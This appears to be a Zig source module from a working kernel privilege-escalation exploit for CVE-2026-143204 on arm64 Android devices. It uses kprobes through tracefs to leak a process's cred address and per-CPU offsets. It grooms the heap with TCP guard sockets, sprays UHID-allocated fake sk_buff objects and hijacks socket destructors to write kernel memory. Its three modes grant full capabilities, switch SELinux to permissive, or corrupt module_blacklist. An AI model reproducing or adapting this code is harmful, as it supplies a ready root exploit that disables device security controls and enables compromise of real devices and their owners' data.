//! CVE-2026-143204 — reclaim the dangling sk_buff with a UHID
//! kmemdup(512) fake object and turn the kCFI-valid destructor
//! (`sock_rfree` / `__sock_wfree`) into a data write.
//!
//! Three write modes share the same stage choreography (port of
//! `full_run_exploit_stage` from p2_ksu5.c):
//!   * .enforce : __sock_wfree on sk = selinux_state - 0x17c, truesize 1
//!                -> selinux_state.enforcing 0x01010101 - 1 = 0x01010100
//!   * .mb      : sock_rfree on sk = &module_blacklist (via per_cpu ptr),
//!                truesize 0x6b000 -> pointer low32 -= 0x6b
//!   * .cap     : sock_rfree on sk = cred + 0x40 - 0xc0, truesize 0x1000
//!                -> cred->cap_effective = 0x1ffffffffff
//!
//! Failure semantics (matching the reference):
//!   * failures before the gate are cleaned up safely and reported as
//!     `.miss` (caller may retry another stage);
//!   * any failure after the gate is `.fatal` — the process must keep all
//!     descriptors alive and quarantine, never exit.

const std = @import("std");
const s = @import("xr_sys.zig");
const sys = @import("sys.zig");
const net = @import("xr_net.zig");
const race = @import("xr_race.zig");
const profile = @import("xr_profile.zig");
const log = @import("log.zig");

const SysError = s.SysError;

pub const GUARD_COUNT = 1648;
const PRE_GUARD_COUNT = 1008;
const FIRST_DRAIN_COUNT = 448;
const RECLAIM_CPUS = 4;
const GUARDS_PER_CPU = 140;
const REMOTE_KICK = 65;
const LOCAL_TAIL = 75;

const PAIR = struct { tx: i32 = -1, rx: i32 = -1 };

const Stage = struct {
    guards: [GUARD_COUNT]PAIR = @splat(PAIR{}),
    listener: i32 = -1,
    pairs_made: u32 = 0,
};

pub const Mode = enum { cap, enforce, mb };

// ---- tracefs -------------------------------------------------------------

const TR = "/sys/kernel/tracing";

fn writeAppend(path: [*:0]const u8, text: []const u8) SysError!void {
    const fd = try sys.open(path, .{ .ACCMODE = .WRONLY, .CREAT = true, .APPEND = true }, 0o644);
    defer sys.close(fd);
    const w = sys.write(fd, text) catch |err| {
        // ENOENT is normal when cleaning up a probe that never existed.
        if (err != error.FileNotFound) log.eprint("[-] write {s} failed err={s}\n", .{ path, @errorName(err) });
        return err;
    };
    if (w != text.len) {
        log.eprint("[-] write {s} short {d}/{d}\n", .{ path, w, text.len });
        return error.InputOutput;
    }
}

fn callGetuid() void {
    _ = s.getuid();
}

/// Disable and delete one irq-group kprobe.  Per-event enable must be cleared
/// before deletion, otherwise the kernel rejects the removal with -EBUSY and
/// stale probes keep firing after a failed upgrade/retry.
fn removeIrqProbe(e: []const u8) void {
    var pbuf: [96]u8 = undefined;
    if (std.fmt.bufPrint(pbuf[0 .. pbuf.len - 1], TR ++ "/events/irq/{s}/enable", .{e})) |p| {
        pbuf[p.len] = 0;
        _ = sys.writeFile(@ptrCast(&pbuf), "0") catch {};
    } else |_| {}
    var buf: [64]u8 = undefined;
    if (std.fmt.bufPrint(&buf, "-:irq/{s}\n", .{e})) |line| {
        writeAppend(TR ++ "/kprobe_events", line) catch {};
    } else |_| {}
}

/// Install the kprobe events used by the chain and switch tracing on.
pub fn setupTrace() !void {
    _ = sys.writeFile(TR ++ "/tracing_on", "0") catch {};
    _ = sys.writeFile(TR ++ "/events/irq/enable", "0") catch {};
    const kp = TR ++ "/kprobe_events";
    // idempotent cleanup of leftovers (including probes from older builds)
    for ([_][]const u8{ "cc", "sbr", "kf", "shr", "kfr", "pcr", "pco", "mb" }) |e| {
        removeIrqProbe(e);
    }
    // Only the three probes the chain actually reads are installed:
    // sbr (rb-node for the fake skb layout), pcr (cred pointer) and pco
    // (__per_cpu_offset).
    const defs = [_][]const u8{
        "p:irq/sbr skb_rbtree_purge root=$arg1:u64 node=+0($arg1):u64 nusers=+0xec(+0($arg1)):u32 ndestr=+0x60(+0($arg1)):u64 nfclone=+0x7e(+0($arg1)):u8\n",
        "r:irq/pcr prepare_creds ret=$retval:u64\n",
        "p:irq/pco __arm64_sys_getuid o0=@__per_cpu_offset:u64 o1=@__per_cpu_offset+8:u64 o2=@__per_cpu_offset+16:u64 o3=@__per_cpu_offset+24:u64 o4=@__per_cpu_offset+32:u64 o5=@__per_cpu_offset+40:u64 o6=@__per_cpu_offset+48:u64 o7=@__per_cpu_offset+56:u64 o8=@__per_cpu_offset+64:u64 o9=@__per_cpu_offset+72:u64\n",
    };
    for (defs, 0..) |d, di| {
        writeAppend(kp, d) catch |err| {
            log.eprint("[-] kprobe def {d} failed err={s}: {s}", .{ di, @errorName(err), d });
            return err;
        };
    }
    // Reference p2_trace.sh keeps a 1024 KiB ring and clears the trace before
    // the final phase so whole-file trace scans stay small.
    _ = sys.writeFile(TR ++ "/buffer_size_kb", "1024") catch {};
    sys.writeFile(TR ++ "/events/irq/enable", "1") catch |err| {
        log.eprint("[-] enable irq failed err={s}\n", .{@errorName(err)});
        return err;
    };
    sys.writeFile(TR ++ "/tracing_on", "1") catch |err| {
        log.eprint("[-] tracing_on failed err={s}\n", .{@errorName(err)});
        return err;
    };
    // The `pco` probe only fires when the current process issues getuid();
    // make sure at least one record exists right after setup.
    callGetuid();
}

/// Re-arm tracing: miuibpf periodically clears the group enable.
fn rearmTrace() void {
    _ = sys.writeFile(TR ++ "/events/irq/enable", "1") catch {};
    _ = sys.writeFile(TR ++ "/tracing_on", "1") catch {};
}

/// Clear the trace ring (echo > trace).  Used before a final phase so the
/// post-gate trace scans stay small; reference app_run.sh clears before
/// p2_ksu6 the same way.
pub fn clearTrace() void {
    _ = sys.writeFile(TR ++ "/trace", "\n") catch {};
}

/// Stop recording after a phase succeeded / on quarantine: leaving the whole
/// irq group + our kprobes enabled keeps flooding the ring (and calling the
/// kprobe handlers) long after the chain finished.
pub fn stopTrace() void {
    _ = sys.writeFile(TR ++ "/tracing_on", "0") catch {};
    _ = sys.writeFile(TR ++ "/events/irq/enable", "0") catch {};
}

/// Final teardown (quarantine or pre-hazard exit): disable tracing and
/// unregister every kprobe this tool may have installed so no BRK traps
/// remain in hot kernel functions (prepare_creds / skb_rbtree_purge /
/// __arm64_sys_getuid / do_filp_open / legacy helper probes).
/// Best-effort; failures must never prevent quarantine.
pub fn cleanupTrace() void {
    _ = sys.writeFile(TR ++ "/tracing_on", "0") catch {};
    _ = sys.writeFile(TR ++ "/events/irq/enable", "0") catch {};
    for ([_][]const u8{ "cc", "sbr", "kf", "shr", "kfr", "pcr", "pco", "mb" }) |e| {
        removeIrqProbe(e);
    }
    _ = sys.writeFile(TR ++ "/buffer_size_kb", "1") catch {};
    _ = sys.writeFile(TR ++ "/trace", "\n") catch {};
}

var g_trace_chunk: [1 << 16]u8 = undefined;
var g_comm_buf: [32]u8 = undefined;

/// Trace lines from unrelated tasks (queued-work, other daemons, even an
/// older quarantined process) carry the same probe fields.  Filter by our
/// own task comm so pcr/sbr/pco/mb always refer to this process.
fn ownComm() []const u8 {
    const text = sys.readFile("/proc/self/comm", &g_comm_buf) catch return "o3pe";
    var end = text.len;
    while (end > 0 and (g_comm_buf[end - 1] == '\n' or g_comm_buf[end - 1] == ' ')) end -= 1;
    if (end == 0) return "o3pe";
    return g_comm_buf[0..end];
}

fn parseLine(line: []const u8, comm: []const u8, tag: []const u8, field: []const u8) ?u64 {
    if (line.len < tag.len + field.len) return null;
    if (std.mem.indexOf(u8, line, comm) == null) return null;
    if (std.mem.indexOf(u8, line, tag) == null) return null;
    const p = std.mem.indexOf(u8, line, field) orelse return null;
    var j = p + field.len;
    var v: u64 = 0;
    var any = false;
    while (j < line.len and line[j] >= '0' and line[j] <= '9') : (j += 1) {
        v = v * 10 + (line[j] - '0');
        any = true;
    }
    if (any and v != 0) return v;
    return null;
}

/// Last non-zero value of `field` after `tag` in /sys/kernel/tracing/trace.
/// Streams the file in 64 KiB chunks so the whole ring is scanned.
pub fn traceLastU64(tag: []const u8, field: []const u8) ?u64 {
    const fd = sys.open(TR ++ "/trace", .{ .ACCMODE = .RDONLY }, 0) catch |err| {
        log.eprint("[-] trace open failed err={s}\n", .{@errorName(err)});
        return null;
    };
    defer sys.close(fd);
    const comm = ownComm();
    var last: ?u64 = null;
    var filled: usize = 0;
    while (true) {
        const n = sys.read(fd, g_trace_chunk[filled..]) catch |err| {
            log.eprint("[-] trace read failed err={s}\n", .{@errorName(err)});
            return null;
        };
        if (n == 0) break;
        filled += n;
        var start: usize = 0;
        while (std.mem.indexOfScalarPos(u8, g_trace_chunk[0..filled], start, '\n')) |nl| {
            if (parseLine(g_trace_chunk[start..nl], comm, tag, field)) |v| last = v;
            start = nl + 1;
            if (start >= filled) break;
        }
        if (start > 0) {
            const rem = filled - start;
            std.mem.copyForwards(u8, g_trace_chunk[0..rem], g_trace_chunk[start..filled]);
            filled = rem;
        }
        if (filled == g_trace_chunk.len) filled = 0;
    }
    if (filled > 0) {
        if (parseLine(g_trace_chunk[0..filled], comm, tag, field)) |v| last = v;
    }
    return last;
}

fn tracePco(cpu: u32) ?u64 {
    // The pco probe records __per_cpu_offset[] into the trace when
    // __arm64_sys_getuid runs; make sure it ran on this process.
    callGetuid();
    var buf: [16]u8 = undefined;
    const f = std.fmt.bufPrint(&buf, "o{d}=", .{cpu}) catch return null;
    return traceLastU64(": pco:", f);
}

/// Fork once: the child's prepare_creds() return value is the address of
/// its own `struct cred`, captured through the pcr probe.
pub fn ownCredSetup() !u64 {
    const pid = try sys.fork();
    if (pid > 0) {
        // The child owns the captured cred and all hazardous state.  Keep the
        // parent parked in wait4 instead of exiting immediately: an early
        // parent exit returns success to the shell/adb and closes the stdout
        // pipe while the child is still exploiting, truncating the log right
        // after the first leak attempt.  The parent holds no hazard fds.
        var wst: i32 = 0;
        _ = sys.wait4(pid, &wst, 0) catch {
            log.event("kind=result status=fail reason=parent_wait_failed", .{});
            log.event("kind=exit code=1", .{});
            sys.exit(1);
        };
        const code: u32 = if ((wst & 0x7f) != 0) 1 else @intCast((wst >> 8) & 0xff);
        sys.exit(code);
    }
    var i: usize = 0;
    while (i < 200) : (i += 1) {
        if (traceLastU64(": pcr:", "ret=")) |ret| return ret;
        sys.usleep(10_000);
    }
    return error.CredNotFound;
}

// ---- status probes -------------------------------------------------------

fn readCapEff() !u64 {
    var buf: [4096]u8 = undefined;
    const text = try sys.readFile("/proc/self/status", &buf);
    const i = std.mem.indexOf(u8, text, "CapEff:") orelse return error.MissingCapEff;
    var j = i + 7;
    while (j < text.len and (text[j] == ' ' or text[j] == '\t')) j += 1;
    var v: u64 = 0;
    var any = false;
    while (j < text.len) : (j += 1) {
        const c = text[j];
        const d: u64 = switch (c) {
            '0'...'9' => c - '0',
            'a'...'f' => c - 'a' + 10,
            'A'...'F' => c - 'A' + 10,
            else => break,
        };
        v = (v << 4) | d;
        any = true;
    }
    return if (any) v else error.MissingCapEff;
}

/// Current process CapEff (for ROOT_PROOF logging after the cap stage).
pub fn capEff() ?u64 {
    return readCapEff() catch null;
}

/// Read the runtime value of the kernel's `module_blacklist` pointer via a
/// kprobe on do_filp_open (`@module_blacklist:u64` fetches the 8 bytes at
/// the symbol, i.e. the char* value).  Returns null when the boot cmdline
/// has no `module_blacklist=` or the variable is NULL.
pub fn readModuleBlacklistPtr() !?u64 {
    var cbuf: [4096]u8 = undefined;
    const cmdline = try sys.readFile("/proc/cmdline", &cbuf);
    if (std.mem.indexOf(u8, cmdline, "module_blacklist=") == null) return null;
    const kp = TR ++ "/kprobe_events";
    try writeAppend(kp, "p:irq/mb do_filp_open mb=@module_blacklist:u64\n");
    _ = sys.writeFile(TR ++ "/tracing_on", "0") catch {};
    _ = sys.writeFile(TR ++ "/events/irq/enable", "1") catch {};
    _ = sys.writeFile(TR ++ "/tracing_on", "1") catch {};
    if (sys.open("/proc/version", .{ .ACCMODE = .RDONLY }, 0)) |fd| {
        sys.close(fd);
    } else |_| {}
    sys.usleep(50_000);
    _ = sys.writeFile(TR ++ "/tracing_on", "0") catch {};
    const v = traceLastU64(": mb:", "mb=");
    // Remove the hot do_filp_open probe again so it does not flood the
    // ring buffer during the final stages.  The irq group must be disabled
    // first, otherwise kprobe_events rejects the removal with -EBUSY.
    _ = sys.writeFile(TR ++ "/events/irq/enable", "0") catch {};
    writeAppend(kp, "-:irq/mb\n") catch |err| {
        log.eprint("[-] mb probe removal failed err={s}\n", .{@errorName(err)});
    };
    rearmTrace();
    return v;
}

pub fn readEnforce() !bool {
    var buf: [32]u8 = undefined;
    const text = try sys.readFile("/sys/fs/selinux/enforce", &buf);
    if (text.len == 0) return error.MissingEnforce;
    return text[0] != '0';
}

// ---- guard sockets -------------------------------------------------------

fn makeGuardListener(st: *Stage) SysError!s.SockaddrIn {
    const fd = try s.socket(s.AF_INET, s.SOCK_STREAM | s.SOCK_CLOEXEC, 0);
    st.listener = fd;
    var one: u32 = 1;
    _ = s.setsockopt(fd, s.SOL_SOCKET, s.SO_REUSEADDR, &one, 4) catch {};
    var local = s.SockaddrIn{ .family = s.AF_INET, .port = 0, .addr = 0x0100007f };
    try s.bind(fd, &local, @sizeOf(s.SockaddrIn));
    try s.listen(fd, 64);
    var addr: s.SockaddrIn = undefined;
    var len: u32 = @sizeOf(s.SockaddrIn);
    try s.getsockname(fd, &addr, &len);
    return addr;
}

fn establishPairs(st: *Stage, addr: *const s.SockaddrIn) SysError!void {
    var i: u32 = 0;
    while (i < GUARD_COUNT) : (i += 1) {
        const tx = try s.socket(s.AF_INET, s.SOCK_STREAM | s.SOCK_CLOEXEC, 0);
        net.setIntOpt(tx, s.IPPROTO_TCP, s.TCP_NODELAY, 1) catch {};
        s.connect(tx, addr, @sizeOf(s.SockaddrIn)) catch |err| {
            sys.close(tx);
            return err;
        };
        const rx = s.accept4(st.listener, s.SOCK_CLOEXEC) catch |err| {
            sys.close(tx);
            return err;
        };
        net.setIntOpt(rx, s.IPPROTO_TCP, s.TCP_NODELAY, 1) catch {};
        st.guards[i] = .{ .tx = tx, .rx = rx };
        st.pairs_made += 1;
    }
}

fn sendOnceByte(fd: i32, b: u8) SysError!void {
    const v = [_]u8{b};
    var tries: u32 = 0;
    while (tries < 1000) : (tries += 1) {
        const n = s.sendto(fd, &v, s.MSG_DONTWAIT | s.MSG_NOSIGNAL) catch |err| switch (err) {
            error.WouldBlock => {
                sys.usleep(1000);
                continue;
            },
            error.Interrupted => continue,
            else => return err,
        };
        if (n == 1) return;
        return error.InputOutput;
    }
    return error.WouldBlock;
}

fn armGuards(st: *Stage, first: u32, end: u32) SysError!void {
    var i = first;
    while (i < end) : (i += 1) {
        try sendOnceByte(st.guards[i].tx, @truncate(i));
    }
    if (!waitGuardsHeld(st, first, end)) return error.TimedOut;
}

fn waitGuardsHeld(st: *Stage, first: u32, end: u32) bool {
    const n = end - first;
    var settled: [26]u64 = @splat(0); // ceil(1648/64)
    var remaining: u32 = n;
    const dl = sys.nowMs() + 5000;
    while (remaining != 0) {
        var i = first;
        while (i < end) : (i += 1) {
            const bit = i - first;
            const mask = @as(u64, 1) << @intCast(bit & 63);
            if ((settled[bit >> 6] & mask) != 0) continue;
            const have = s.fionread(st.guards[i].rx) catch continue;
            if (have != 1) continue;
            const unacked = race.readUnacked(st.guards[i].tx) catch continue;
            if (unacked == 0) {
                settled[bit >> 6] |= mask;
                remaining -= 1;
            }
        }
        if (remaining == 0) return true;
        if (sys.nowMs() >= dl or s.expired()) return false;
        s.schedYield();
    }
    return true;
}

fn drainGuard(st: *Stage, idx: u32) SysError!void {
    const dl = sys.nowMs() + 2000;
    var b: [1]u8 = undefined;
    while (true) {
        const n = s.recvfrom(st.guards[idx].rx, &b, s.MSG_DONTWAIT) catch |err| switch (err) {
            error.WouldBlock, error.Interrupted => {
                if (sys.nowMs() >= dl or s.expired()) return error.TimedOut;
                s.schedYield();
                continue;
            },
            else => return err,
        };
        if (n == 1) return;
        return error.InputOutput;
    }
}

fn drainRange(st: *Stage, first: u32, end: u32) SysError!void {
    var i = first;
    while (i < end) : (i += 1) {
        try drainGuard(st, i);
    }
}

fn drainRangeReverse(st: *Stage, first: u32, end: u32) SysError!void {
    var i = end;
    while (i > first) {
        i -= 1;
        try drainGuard(st, i);
    }
}

fn reclaimReserved(st: *Stage, cpus: [4]u32) SysError!void {
    var i: u32 = 0;
    while (i < RECLAIM_CPUS) : (i += 1) {
        const first = PRE_GUARD_COUNT - (i + 1) * GUARDS_PER_CPU;
        const end = first + GUARDS_PER_CPU;
        const remote_first = end - REMOTE_KICK;
        const donor = (i + 1) % RECLAIM_CPUS;
        _ = s.setAffinity(cpus[donor]) catch {};
        try drainRangeReverse(st, remote_first, end);
    }
    sys.usleep(1000);
    i = 0;
    while (i < RECLAIM_CPUS) : (i += 1) {
        const first = PRE_GUARD_COUNT - (i + 1) * GUARDS_PER_CPU;
        _ = s.setAffinity(cpus[i]) catch {};
        try drainRangeReverse(st, first, first + LOCAL_TAIL);
    }
}

// ---- UHID spray ----------------------------------------------------------

const UHID_MAX = 8192;
var g_uhid_fds: [UHID_MAX]i32 = @splat(-1);
var g_uhid_total: u32 = 0; // fds opened (preopen + on-demand)
var g_uhid_used: u32 = 0; // fds that already received CREATE2

fn uhidReset() void {
    // Drop bookkeeping only; descriptors opened by an earlier successful
    // stage are hazardous and stay open for the lifetime of the process.
    g_uhid_total = 0;
    g_uhid_used = 0;
}

/// Pre-open /dev/uhid descriptors so the spray itself only does writes.
fn uhidPreopen(count: u32) void {
    var i: u32 = 0;
    while (i < count and g_uhid_total < UHID_MAX) : (i += 1) {
        const fd = sys.open("/dev/uhid", .{ .ACCMODE = .RDWR, .CLOEXEC = true }, 0) catch break;
        g_uhid_fds[g_uhid_total] = fd;
        g_uhid_total += 1;
    }
}

const UHID_EVENT_SIZE = 4380;
const OFF_CREATE2_NAME = 0x04;
const OFF_RD_SIZE = 0x104;
const OFF_BUS = 0x106;
const OFF_VENDOR = 0x108;
const OFF_PRODUCT = 0x10c;
const OFF_RDDATA = 0x118;

var g_ev: [UHID_EVENT_SIZE]u8 = @splat(0);

fn uhidSprayOne(blob: *const [512]u8, tag: u32) !void {
    var fd: i32 = -1;
    if (g_uhid_used < g_uhid_total) {
        fd = g_uhid_fds[g_uhid_used];
    } else {
        if (g_uhid_total >= UHID_MAX) return error.UhidExhausted;
        const opened = try sys.open("/dev/uhid", .{ .ACCMODE = .RDWR, .CLOEXEC = true }, 0);
        fd = opened;
        g_uhid_fds[g_uhid_total] = fd;
        g_uhid_total += 1;
    }
    const used_idx = g_uhid_used;
    g_uhid_used += 1;

    @memset(&g_ev, 0);
    std.mem.writeInt(u32, g_ev[0..4], 11, .little); // UHID_CREATE2
    _ = std.fmt.bufPrint(g_ev[OFF_CREATE2_NAME..][0..64], "p2{d}", .{tag}) catch {};
    std.mem.writeInt(u16, g_ev[OFF_RD_SIZE..][0..2], 512, .little);
    std.mem.writeInt(u16, g_ev[OFF_BUS..][0..2], 3, .little);
    std.mem.writeInt(u32, g_ev[OFF_VENDOR..][0..4], 0x1234, .little);
    std.mem.writeInt(u32, g_ev[OFF_PRODUCT..][0..4], 0x5678, .little);
    @memcpy(g_ev[OFF_RDDATA..][0..512], blob);
    const w = sys.write(fd, &g_ev) catch |err| {
        sys.close(fd);
        g_uhid_fds[used_idx] = -1;
        return err;
    };
    if (w != UHID_EVENT_SIZE) {
        sys.close(fd);
        g_uhid_fds[used_idx] = -1;
        return error.ShortWrite;
    }
}

// ---- fake object ---------------------------------------------------------

fn put64(b: []u8, off: usize, v: u64) void {
    std.mem.writeInt(u64, b[off..][0..8], v, .little);
}
fn put32(b: []u8, off: usize, v: u32) void {
    std.mem.writeInt(u32, b[off..][0..4], v, .little);
}

fn addSlide(base: u64, slide: u64) ?u64 {
    if (slide >= 0x10000000000) return null;
    const v = base +% slide;
    if (v < base) return null;
    if ((v >> 48) != 0xffff) return null;
    return v;
}

pub const FakeParams = struct {
    node: u64,
    cred: u64,
    pcoff: u64,
    slide: u64,
    /// For .mb: address of the `module_blacklist` pointer variable
    /// (link address + slide is computed by the caller).
    mb_target: u64 = 0,
};

/// Build the 512-byte fake sk_buff for the requested write primitive.
pub fn buildBlob(blob: *[512]u8, mode: Mode, p: *const FakeParams) error{InvalidBlob}!void {
    const obj = p.node & ~@as(u64, 0x1ff);
    const fake: usize = @intCast(p.node - obj);
    @memset(blob, 0);
    put64(blob, fake + 0x0, 3);
    blob[fake + 0x7e] = @intCast((if (fake == 0) @as(u32, 1) else @as(u32, 2)) << 2);
    put32(blob, fake + 0xec, 1);
    put32(blob, 496, 2);

    switch (mode) {
        .enforce => {
            const wfree = addSlide(profile.SOCK_WFREE_CLR, p.slide) orelse return error.InvalidBlob;
            const state = addSlide(profile.SELINUX_STATE, p.slide) orelse return error.InvalidBlob;
            put64(blob, fake + 0x18, state -% 0x17c);
            put64(blob, fake + 0x60, wfree);
            put32(blob, fake + 0xe8, 1);
        },
        .cap, .mb => {
            const sk_off: usize = 0x50;
            const proto_off: usize = 0x28;
            const rfree = addSlide(profile.SOCK_RFREE, p.slide) orelse return error.InvalidBlob;
            const truesize: u32 = if (mode == .cap) 0x1000 else 0x6b000;
            const target: u64 = if (mode == .cap) p.cred + 0x40 else blk: {
                if (p.mb_target == 0) return error.InvalidBlob;
                break :blk p.mb_target;
            };
            // per_cpu_ptr(per_cpu_fw_alloc, cpu) adds __per_cpu_offset[cpu]
            // (a kernel-space value, often larger than the link/runtime
            // target).  The subtraction is intentionally modulo 2^64, as in
            // the reference; a plain `<` guard would reject valid devices.
            put64(blob, fake + 0x18, obj + sk_off);
            put64(blob, fake + 0x60, rfree);
            put32(blob, fake + 0xe8, truesize);
            put64(blob, sk_off + 0x28, obj + proto_off);
            put64(blob, proto_off + 0x100, obj + 0x1d8);
            put64(blob, proto_off + 0x108, target -% p.pcoff);
        },
    }
}

// ---- stage cleanup -------------------------------------------------------

const StageCtx = struct {
    old_cpu: u32,
    morph_cpu: u32,
    v_cpu: u32,
    q_cpu: u32,
};

/// Safe cleanup for a gate miss (no dangling object from THIS stage):
/// drain the pre-armed guards, then abortively close every guard socket.
fn cleanupSafe(st: *Stage, ctx: StageCtx, pre_armed: bool) void {
    if (pre_armed) {
        const cpus = [4]u32{ ctx.q_cpu, ctx.v_cpu, ctx.morph_cpu, ctx.old_cpu };
        _ = s.setAffinity(ctx.q_cpu) catch {};
        drainRange(st, 0, FIRST_DRAIN_COUNT) catch {};
        reclaimReserved(st, cpus) catch {};
        _ = s.setAffinity(ctx.q_cpu) catch {};
    }
    var ling = s.Linger{ .onoff = 1, .linger = 0 };
    var i: u32 = 0;
    while (i < st.pairs_made) : (i += 1) {
        if (st.guards[i].tx >= 0) {
            _ = s.setsockopt(st.guards[i].tx, s.SOL_SOCKET, s.SO_LINGER, &ling, @sizeOf(s.Linger)) catch {};
            sys.close(st.guards[i].tx);
            st.guards[i].tx = -1;
        }
        if (st.guards[i].rx >= 0) {
            _ = s.setsockopt(st.guards[i].rx, s.SOL_SOCKET, s.SO_LINGER, &ling, @sizeOf(s.Linger)) catch {};
            sys.close(st.guards[i].rx);
            st.guards[i].rx = -1;
        }
    }
    if (st.listener >= 0) {
        sys.close(st.listener);
        st.listener = -1;
    }
    st.pairs_made = 0;
    // NOTE: do NOT release UHID descriptors here.  A gate miss / prime-only
    // warmup opens no UHID fds of its own; g_uhid_fds may still describe the
    // 4928 fake-skb holders of an earlier successful phase, which are
    // hazardous and must stay open for the lifetime of the process.
}

const Setup = struct {
    st: Stage = .{},
    addr: s.SockaddrIn = undefined,
    pre_armed: bool = false,
};

/// Bring up listener + 1648 guard pairs and arm the prime / reserved guards.
fn bringUp(setup: *Setup, ctx: StageCtx) !void {
    _ = s.setAffinity(ctx.q_cpu) catch {};
    setup.addr = try makeGuardListener(&setup.st);
    try establishPairs(&setup.st, &setup.addr);
    try armGuards(&setup.st, 0, FIRST_DRAIN_COUNT);
    const cpus = [4]u32{ ctx.q_cpu, ctx.v_cpu, ctx.morph_cpu, ctx.old_cpu };
    var i: u32 = 0;
    while (i < RECLAIM_CPUS) : (i += 1) {
        const first = PRE_GUARD_COUNT - (i + 1) * GUARDS_PER_CPU;
        _ = s.setAffinity(cpus[i]) catch {};
        try armGuards(&setup.st, first, first + GUARDS_PER_CPU);
    }
    setup.pre_armed = true;
}

// ---- final stage ---------------------------------------------------------

/// Run one final stage for `mode`.
/// `mb_target` must be the runtime address (already +slide) of the
/// `module_blacklist` pointer variable for `.mb`.
/// `port_bias` should differ per phase so ports are never reused while
/// earlier hazard sockets are still open.
pub fn runStage(mode: Mode, stage: u32, port_bias: u32, delay_us: u32, filter: []const net.SockFilter, old_cpu: u32, morph_cpu: u32, v_cpu: u32, q_cpu: u32, slide: u64, cred: u64, mb_target: u64, prime_only: bool) s.Outcome {
    const ctx = StageCtx{ .old_cpu = old_cpu, .morph_cpu = morph_cpu, .v_cpu = v_cpu, .q_cpu = q_cpu };
    var setup: Setup = .{};
    const st = &setup.st;

    bringUp(&setup, ctx) catch {
        cleanupSafe(st, ctx, setup.pre_armed);
        return if (race.hazard_retained) .fatal else .miss;
    };
    if (prime_only) {
        _ = s.setAffinity(q_cpu) catch {};
        drainRange(st, 0, FIRST_DRAIN_COUNT) catch {};
        const cpus = [4]u32{ q_cpu, v_cpu, morph_cpu, old_cpu };
        reclaimReserved(st, cpus) catch {};
        cleanupSafe(st, ctx, false);
        return .ok;
    }

    // Fresh ring per attempt: a gate miss leaves thousands of irq/softirq
    // records and a later stage's sbr/pco entries must not be overwritten
    // or buried behind stale records.
    clearTrace();
    rearmTrace();
    const cfg = race.Config{
        .delay_us = delay_us,
        .lead_ns = 10_000,
        .port_offset = (8 + stage) * 32 + port_bias,
    };
    const run = race.runDualRace(&cfg, filter, old_cpu, morph_cpu, v_cpu, q_cpu);
    if (run.outcome == .fatal) {
        // The victim was morphed and left dangling, but a post-gate barrier
        // failed: the heap is tainted, do not retry.
        return .fatal;
    }
    if (run.outcome == .miss) {
        // Gate miss (possibly after a morph that left held fds, which stay
        // open): safe to retry another stage.
        cleanupSafe(st, ctx, true);
        return .miss;
    }

    // ---- gate passed: every failure below is fatal (quarantine) ----
    const node = traceLastU64(": sbr:", "node=") orelse {
        log.eprint("[-] trace node missing\n", .{});
        return .fatal;
    };
    const pcoff = tracePco(old_cpu) orelse {
        log.eprint("[-] trace pcoff missing\n", .{});
        return .fatal;
    };
    if (cred == 0) {
        log.eprint("[-] cred missing\n", .{});
        return .fatal;
    }
    log.print("[*] mode={s} node={x} pcoff={x} cred={x}\n", .{ @tagName(mode), node, pcoff, cred });
    // Everything the trace was needed for is now in userspace; stop the
    // event flood before the guard drain / UHID spray / purge.
    stopTrace();

    const fds = run.result.fds.?;

    // 4928 preopened uhid fds: 4 batches x 1232.
    uhidReset();
    uhidPreopen(308 * 4 * RECLAIM_CPUS);

    _ = s.setAffinity(q_cpu) catch {};
    armGuards(st, PRE_GUARD_COUNT, GUARD_COUNT) catch return .fatal;
    drainRange(st, 0, FIRST_DRAIN_COUNT) catch return .fatal;

    var ling = s.Linger{ .onoff = 1, .linger = 0 };
    s.setsockopt(fds.q, s.SOL_SOCKET, s.SO_LINGER, &ling, @sizeOf(s.Linger)) catch return .fatal;
    sys.close(fds.q);

    drainRangeReverse(st, PRE_GUARD_COUNT, GUARD_COUNT) catch return .fatal;
    const cpus = [4]u32{ q_cpu, v_cpu, morph_cpu, old_cpu };
    reclaimReserved(st, cpus) catch return .fatal;

    var blob: [512]u8 = undefined;
    buildBlob(&blob, mode, &.{ .node = node, .cred = cred, .pcoff = pcoff, .slide = slide, .mb_target = mb_target }) catch return .fatal;

    var tag: u32 = 0;
    var i: u32 = 0;
    while (i < RECLAIM_CPUS) : (i += 1) {
        _ = s.setAffinity(cpus[i]) catch {};
        var k: u32 = 0;
        while (k < 308 * 4) : (k += 1) {
            uhidSprayOne(&blob, tag) catch |err| {
                log.eprint("[-] uhid spray failed at {d}/{d} (used={d}) err={s}\n", .{ tag, 308 * 4 * RECLAIM_CPUS, g_uhid_used, @errorName(err) });
                return .fatal;
            };
            tag += 1;
        }
    }
    log.print("[*] SPRAY uhid={d}\n", .{g_uhid_used});

    var unspec = s.Sockaddr{ .family = s.AF_UNSPEC, .data = @splat(0) };
    s.connect(fds.victim, &unspec, @sizeOf(s.Sockaddr)) catch return .fatal;

    switch (mode) {
        .cap => {
            const capeff = readCapEff() catch return .fatal;
            log.print("[*] CAPEFF {x}\n", .{capeff});
            if (capeff == 0) return .fatal;
        },
        .enforce => {
            const enf = readEnforce() catch return .fatal;
            log.print("[*] ENFORCE {d}\n", .{@intFromBool(enf)});
            if (enf) return .fatal;
        },
        .mb => {
            log.print("[*] MB_PURGED\n", .{});
        },
    }
    return .ok;
}
